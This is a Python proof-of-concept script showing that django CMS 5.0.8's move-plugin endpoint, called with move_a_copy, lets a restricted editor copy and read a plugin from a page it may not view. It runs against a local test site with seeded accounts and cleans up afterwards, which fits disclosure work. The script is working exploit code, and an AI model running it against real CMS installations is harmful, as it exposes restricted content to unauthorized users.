"""Proof: django CMS 5.0.8 - "paste" (move_plugin with move_a_copy) copies any plugin
from a placeholder the user cannot read into one they can edit, leaking its content.
The GHSA-4xfr-4p46-gc6p fix added source-side checks only to copy_plugins' clipboard paths.
usage: python3 -I proof.py http://127.0.0.1:8000"""
import sys, re, json, secrets, urllib.request, urllib.parse, urllib.error, http.cookiejar

BASE = (sys.argv[1] if len(sys.argv) > 1 else "http://127.0.0.1:8000").rstrip("/")
PW = "Local-test-only-0001!"
ADM = "/en/admin/cms/placeholder/"


def fail(msg):
    print("FAIL:", msg)
    print("PROOF: FAILED")
    sys.exit(1)


class Session:
    def __init__(self, user):
        self.user = user
        self.cj = http.cookiejar.CookieJar()
        self.op = urllib.request.build_opener(urllib.request.HTTPCookieProcessor(self.cj))
        self.req("GET", "/en/admin/login/")
        self.req("POST", "/en/admin/login/", {"username": user, "password": PW, "next": "/en/admin/"})
        st, body = self.req("GET", "/en/admin/")
        if st != 200 or 'id="login-form"' in body:
            fail("cannot log in as %s" % user)

    def csrf(self):
        return next((c.value for c in self.cj if c.name == "csrftoken"), "")

    def req(self, method, path, data=None):
        headers = {"Referer": BASE + "/en/admin/"}
        payload = None
        if data is not None:
            data = dict(data)
            data.setdefault("csrfmiddlewaretoken", self.csrf())
            payload = urllib.parse.urlencode(data).encode()
            headers["X-CSRFToken"] = self.csrf()
        rq = urllib.request.Request(BASE + path, data=payload, method=method, headers=headers)
        try:
            r = self.op.open(rq, timeout=30)
            return r.status, r.read().decode("utf-8", "replace")
        except urllib.error.HTTPError as e:
            return e.code, e.read().decode("utf-8", "replace")


admin = Session("siteadmin")   # set-up only: locating ids of the seeded pages
editor = Session("editor")     # attacker: may edit only "Editor area"
director = Session("director") # owner of "Board minutes"

# --- locate PageContent content type and the two pages' content objects ---
ct = None
for cand in range(1, 120):
    st, body = admin.req("GET", ADM + "object/%d/structure/1/" % cand)
    if st == 200 and "cms-placeholder-" in body and "<title>" in body:
        if re.search(r"<title>\s*\S", body):
            ct = cand
            break
if ct is None:
    fail("could not find PageContent content type")

pages = {}
misses = 0
for oid in range(1, 400):
    st, body = admin.req("GET", ADM + "object/%d/structure/%d/" % (ct, oid))
    if st != 200:
        misses += 1
        if misses > 30:
            break
        continue
    misses = 0
    m = re.search(r"<title>\s*([^<]*?)\s*</title>", body) or re.search(r"<title>\s*([^<\n]*)", body)
    title = m.group(1).strip() if m else ""
    phs = re.findall(r"cms-placeholder-(\d+)", body)
    if title and phs and title not in pages:
        pages[title] = (oid, int(phs[0]))
if "Board minutes" not in pages or "Editor area" not in pages:
    fail("seeded pages not found: %r" % list(pages))
board_obj, board_ph = pages["Board minutes"]
area_obj, area_ph = pages["Editor area"]
print("PageContent ct=%d; Board minutes content=%d placeholder=%d; Editor area content=%d placeholder=%d"
      % (ct, board_obj, board_ph, area_obj, area_ph))

# --- director (legitimate owner) plants a fresh secret on the restricted page ---
SECRET = "PROOF-SECRET-" + secrets.token_hex(8)
def plugin_ids(sess, obj):
    st, body = sess.req("GET", ADM + "object/%d/structure/%d/" % (ct, obj))
    return st, body, set(int(x) for x in re.findall(r"cms-draggable-(\d+)", body))
_, _, before = plugin_ids(director, board_obj)
q = urllib.parse.urlencode({"placeholder_id": board_ph, "plugin_type": "NotePlugin",
                            "plugin_language": "en", "plugin_position": len(before) + 1})
st, body = director.req("POST", ADM + "add-plugin/?" + q, {"body": SECRET})
st2, body2, after = plugin_ids(director, board_obj)
new = sorted(after - before)
if not new or SECRET not in body2:
    fail("director could not create secret plugin (status %s)" % st)
secret_plugin = new[-1]
print("director created Note plugin %d on 'Board minutes' containing %s" % (secret_plugin, SECRET))

# --- controls: editor is denied every normal way of reading it ---
ok = True
st, body = editor.req("GET", ADM + "object/%d/structure/%d/" % (ct, board_obj))
print("control: editor structure view of Board minutes -> %d, secret visible=%s" % (st, SECRET in body))
ok &= st == 404 and SECRET not in body
st, body = editor.req("GET", ADM + "edit-plugin/%d/" % secret_plugin)
print("control: editor edit-plugin %d -> %d, secret visible=%s" % (secret_plugin, st, SECRET in body))
ok &= st in (403, 404) and SECRET not in body
st, body = editor.req("POST", ADM + "copy-plugins/", {"source_language": "en", "source_placeholder_id": board_ph,
                      "target_language": "en", "target_placeholder_id": area_ph})
print("control: editor copy-plugins placeholder->own placeholder -> %d, secret visible=%s" % (st, SECRET in body))
ok &= st == 403 and SECRET not in body
st, body = editor.req("GET", ADM + "object/%d/edit/%d/" % (ct, area_obj))
m = re.search(r'"clipboard":\s*\{\s*"id":\s*"(\d+)"', body)
if m:
    clip = int(m.group(1))
    st, body = editor.req("POST", ADM + "copy-plugins/", {"source_language": "en", "source_placeholder_id": board_ph,
                          "source_plugin_id": secret_plugin, "target_language": "en", "target_placeholder_id": clip})
    print("control: editor copy-plugins plugin->clipboard (the fixed path) -> %d, secret visible=%s" % (st, SECRET in body))
    ok &= st == 403 and SECRET not in body
if not ok:
    fail("controls did not hold; permission rule not in effect")

# --- the gap: 'paste' an arbitrary plugin id into the editor's own placeholder ---
_, _, area_before = plugin_ids(editor, area_obj)
st, body = editor.req("POST", ADM + "move-plugin/", {"plugin_id": secret_plugin, "placeholder_id": area_ph,
                      "target_language": "en", "move_a_copy": "true", "target_position": len(area_before) + 1})
print("gap: editor move-plugin(move_a_copy) of plugin %d into Editor area -> %d, secret in response=%s"
      % (secret_plugin, st, SECRET in body))
st2, body2, area_after = plugin_ids(editor, area_obj)
copies = sorted(area_after - area_before)
leaked = st == 200 and SECRET in body and SECRET in body2 and copies
if copies:
    st3, body3 = editor.req("GET", ADM + "edit-plugin/%d/" % copies[-1])
    print("gap: editor edit-plugin %d (the copy) -> %d, secret visible=%s" % (copies[-1], st3, SECRET in body3))
    leaked = leaked and SECRET in body3
    # cleanup
    for pid in copies:
        editor.req("POST", ADM + "delete-plugin/%d/" % pid, {"post": "yes"})
director.req("POST", ADM + "delete-plugin/%d/" % secret_plugin, {"post": "yes"})

if not leaked:
    fail("gap not reproduced")
print("editor read %s from a page it may not view or edit" % SECRET)
print("PROOF: OK")
sys.exit(0)
